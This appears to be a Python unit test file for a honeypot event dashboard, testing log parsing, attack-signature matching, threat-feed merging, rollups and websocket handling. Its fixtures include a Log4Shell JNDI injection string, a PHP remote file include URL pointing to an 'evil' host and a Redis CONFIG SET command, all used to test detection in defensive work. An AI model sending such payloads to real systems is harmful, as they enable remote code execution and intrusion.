"""Pure-logic tests: no database needed."""
import asyncio
from datetime import datetime, timedelta, timezone

import intel
import parsing
import queries
import rollups
import signatures
from hub import Hub

NOW = datetime(2026, 11, 28, 15, 37, tzinfo=timezone.utc)


# --- parsing ---------------------------------------------------------------

def test_cowrie_login_is_normalized():
    ev = parsing.normalize({
        "eventid": "cowrie.login.failed", "src_ip": "1.2.3.4", "username": "root",
        "password": "123456", "timestamp": "2026-11-28T15:30:00.123Z", "honeypot_host": "hp-eu-01",
    }, NOW)
    assert ev["event_type"] == "cowrie.login.failed"
    assert ev["protocol"] == "ssh" and ev["software"] == "cowrie"
    assert ev["ts"] == datetime(2026, 11, 28, 15, 30, 0, 123000, tzinfo=timezone.utc)
    assert ev["honeypot"] == "hp-eu-01"


def test_cowrie_session_noise_and_bad_ip_are_skipped():
    assert parsing.normalize({"eventid": "cowrie.session.connect", "src_ip": "1.2.3.4"}, NOW) is None
    assert parsing.normalize({"eventid": "cowrie.login.failed", "src_ip": "not-an-ip"}, NOW) is None


def test_future_timestamp_is_clamped_to_now():
    ev = parsing.normalize({"eventid": "cowrie.login.failed", "src_ip": "1.2.3.4",
                            "timestamp": "2030-01-01T00:00:00Z"}, NOW)
    assert ev["ts"] == NOW


def test_opencanary_redis_command():
    ev = parsing.normalize({"logtype": 17001, "src_host": "5.6.7.8", "utc_time": "2026-11-28 15:00:00.000000",
                            "logdata": {"CMD": "CONFIG SET dir /tmp"}}, NOW)
    assert (ev["event_type"], ev["protocol"], ev["command"]) == ("opencanary.redis.command", "redis", "CONFIG SET dir /tmp")


def test_opencanary_cmd_only_counts_as_command_for_redis():
    # Regression: operator precedence used to set `command` for any protocol with a CMD field.
    ev = parsing.normalize({"logtype": 2000, "src_host": "5.6.7.8", "logdata": {"CMD": "USER x", "USERNAME": "x"}}, NOW)
    assert ev["command"] is None and ev["username"] == "x"


def test_opencanary_unknown_logtype_is_dropped():
    assert parsing.normalize({"logtype": 1001, "src_host": "5.6.7.8"}, NOW) is None


def test_mongo_key_is_safe():
    assert parsing.mongo_key("cowrie.login.failed") == "cowrie|login|failed"
    assert parsing.mongo_key("$where") == "where"


# --- signatures ------------------------------------------------------------

def test_signature_labels_are_valid_mongo_field_names():
    for label in signatures.TECHNIQUE_META:
        assert "." not in label and not label.startswith("$"), label


def test_exploit_signatures():
    assert signatures.match_technique("opencanary.http.request", "/?x=${jndi:ldap://a/b}", None)["cve"] == "CVE-2021-44228"
    t = signatures.match_technique("cowrie.command.input", None, "echo OK")
    assert t["label"] == "Shell liveness check"
    rfi = signatures.match_technique("opencanary.http.request", "/index.php?page=http://evil/x", None)
    assert rfi == {"label": "PHP remote file include", "cve": None, "tier": "technique"}


def test_event_type_fallback():
    assert signatures.match_technique("cowrie.login.failed", None, None)["label"] == "SSH brute force"
    assert signatures.match_technique("cowrie.session.file_download", None, None) is None


# --- threat feeds ----------------------------------------------------------

def test_feed_refresh_does_not_wipe_other_feeds():
    # Regression: refreshing OTX/Feodo used to clear the AbuseIPDB blacklist every 5 minutes.
    f = intel.ThreatFeeds()
    f.replace_blacklist({"9.9.9.9"}, NOW)
    f.replace_otx({"1.1.1.1": "Pulse A"})
    f.replace_feodo({"2.2.2.2"})
    f.merge_otx({"3.3.3.3": "Pulse B"})
    f.replace_feodo({"2.2.2.2"})
    assert f.lookup("9.9.9.9") == "AbuseIPDB Blacklist"
    assert f.lookup("1.1.1.1") == "Pulse A"  # incremental OTX update keeps the full load
    assert f.lookup("3.3.3.3") == "Pulse B"
    assert f.lookup("2.2.2.2") == "Feodo Tracker"
    assert f.lookup("8.8.8.8") is None


def test_parse_shodan():
    d = intel.parse_shodan({"ports": [443, 22], "vulns": {"CVE-1": {}}, "org": "X",
                            "data": [{"product": "OpenSSH", "version": "8.9", "http": {"title": " t "}}]})
    assert d["ports"] == [22, 443] and d["vulns"] == ["CVE-1"]
    assert d["banners"] == ["OpenSSH 8.9"] and d["http_titles"] == ["t"]


# --- rollups ---------------------------------------------------------------

def _event(**kw):
    ev = {"ts": NOW, "src_ip": "1.2.3.4", "event_type": "cowrie.login.failed", "protocol": "ssh",
          "honeypot": "hp", "software": "cowrie", "src_country_code": "DE", "username": "root",
          "password": "123456", "command": None, "path": None, "org": None, "technique": None,
          "known_threat": False}
    ev.update(kw)
    return ev


def test_rollup_keys():
    keys = dict(rollups.event_keys(_event(known_threat=True), is_new_ip=True))
    assert keys["hour"] == "15" and keys["password"] == "123456"
    assert ("flag", "new_ip") in rollups.event_keys(_event(), is_new_ip=True)
    assert ("flag", "known_threat") in rollups.event_keys(_event(known_threat=True), is_new_ip=False)


def test_sha1_passwords_are_not_counted():
    keys = rollups.event_keys(_event(password="a" * 40), is_new_ip=False)
    assert not any(d == "password" for d, _ in keys)


def test_buffer_restore_merges_counts():
    b = rollups.RollupBuffer()
    b.record(_event(), is_new_ip=False)
    drained = b.drain()
    b.record(_event(), is_new_ip=False)
    b.restore(drained)
    assert b.drain()[(rollups.day_of(NOW), "total", "all")] == 2


# --- time buckets ----------------------------------------------------------

def test_hourly_buckets_end_with_current_hour():
    # Regression: the 24h chart always showed 0 for the current hour.
    b = queries.hourly_buckets(NOW)
    assert len(b) == 24 and b[-1] == datetime(2026, 11, 28, 15, tzinfo=timezone.utc)
    assert b[0] == b[-1] - timedelta(hours=23)


def test_daily_buckets_include_today():
    # Regression: the 7d chart always showed 0 for today.
    b = queries.daily_buckets(7, NOW)
    assert len(b) == 7 and b[-1] == rollups.day_of(NOW)


# --- websocket hub ---------------------------------------------------------

class _FakeWS:
    def __init__(self):
        self.sent, self.closed = [], asyncio.Event()

    async def accept(self):
        pass

    async def close(self, code=1000):
        self.close_code = code

    async def send_text(self, msg):
        self.sent.append(msg)

    async def receive_text(self):
        await self.closed.wait()
        raise RuntimeError("disconnected")


async def test_broadcast_while_clients_come_and_go():
    # Regression: iterating the client set across awaits raised "Set changed size during
    # iteration", and because broadcast ran before persist, the event was never stored.
    hub = Hub()
    clients = [_FakeWS() for _ in range(20)]
    serving = [asyncio.create_task(hub.serve(ws)) for ws in clients]
    await asyncio.sleep(0)
    for i in range(50):
        hub.broadcast({"n": i})
        if i % 5 == 0:
            clients[i // 5].closed.set()
        await asyncio.sleep(0)
    for ws in clients:
        ws.closed.set()
    await asyncio.gather(*serving)
    assert len(hub) == 0
    assert len(clients[-1].sent) == 50


async def test_hub_refuses_clients_over_the_cap():
    hub = Hub(max_clients=2)
    clients = [_FakeWS() for _ in range(3)]
    serving = [asyncio.create_task(hub.serve(ws)) for ws in clients]
    await asyncio.sleep(0)
    assert len(hub) == 2
    assert getattr(clients[2], "close_code", None) == 1013
    for ws in clients:
        ws.closed.set()
    await asyncio.gather(*serving)
    assert len(hub) == 0


async def test_ttl_cache_stays_bounded():
    from queries import TTLCache

    c = TTLCache(max_entries=10)

    async def val():
        return 1

    for i in range(100):
        await c.get(("ip", i), 60, val)
    assert len(c._data) <= 10
    assert len(c._locks) <= 10


# --- liveness probe ----------------------------------------------------------

async def test_healthz_fails_when_startup_or_consumer_dies():
    import threading
    from types import SimpleNamespace

    import httpx

    from main import create_app

    app = create_app(start_pipeline=False)

    async def call():
        async with httpx.AsyncClient(transport=httpx.ASGITransport(app=app), base_url="http://t") as c:
            return (await c.get("/healthz")).status_code

    assert await call() == 200  # no lifespan state at all

    async def broken():
        raise RuntimeError("mongo down")

    app.state.boot_task = asyncio.create_task(broken())
    await asyncio.gather(app.state.boot_task, return_exceptions=True)
    assert await call() == 503  # boot died

    app.state.boot_task = None
    done = asyncio.get_running_loop().create_future()
    done.set_result(None)
    app.state.pipeline = SimpleNamespace(_consumer=done, _stop=threading.Event())
    assert await call() == 503  # consumer thread exited unasked
    app.state.pipeline._stop.set()
    assert await call() == 200  # normal shutdown is not a failure
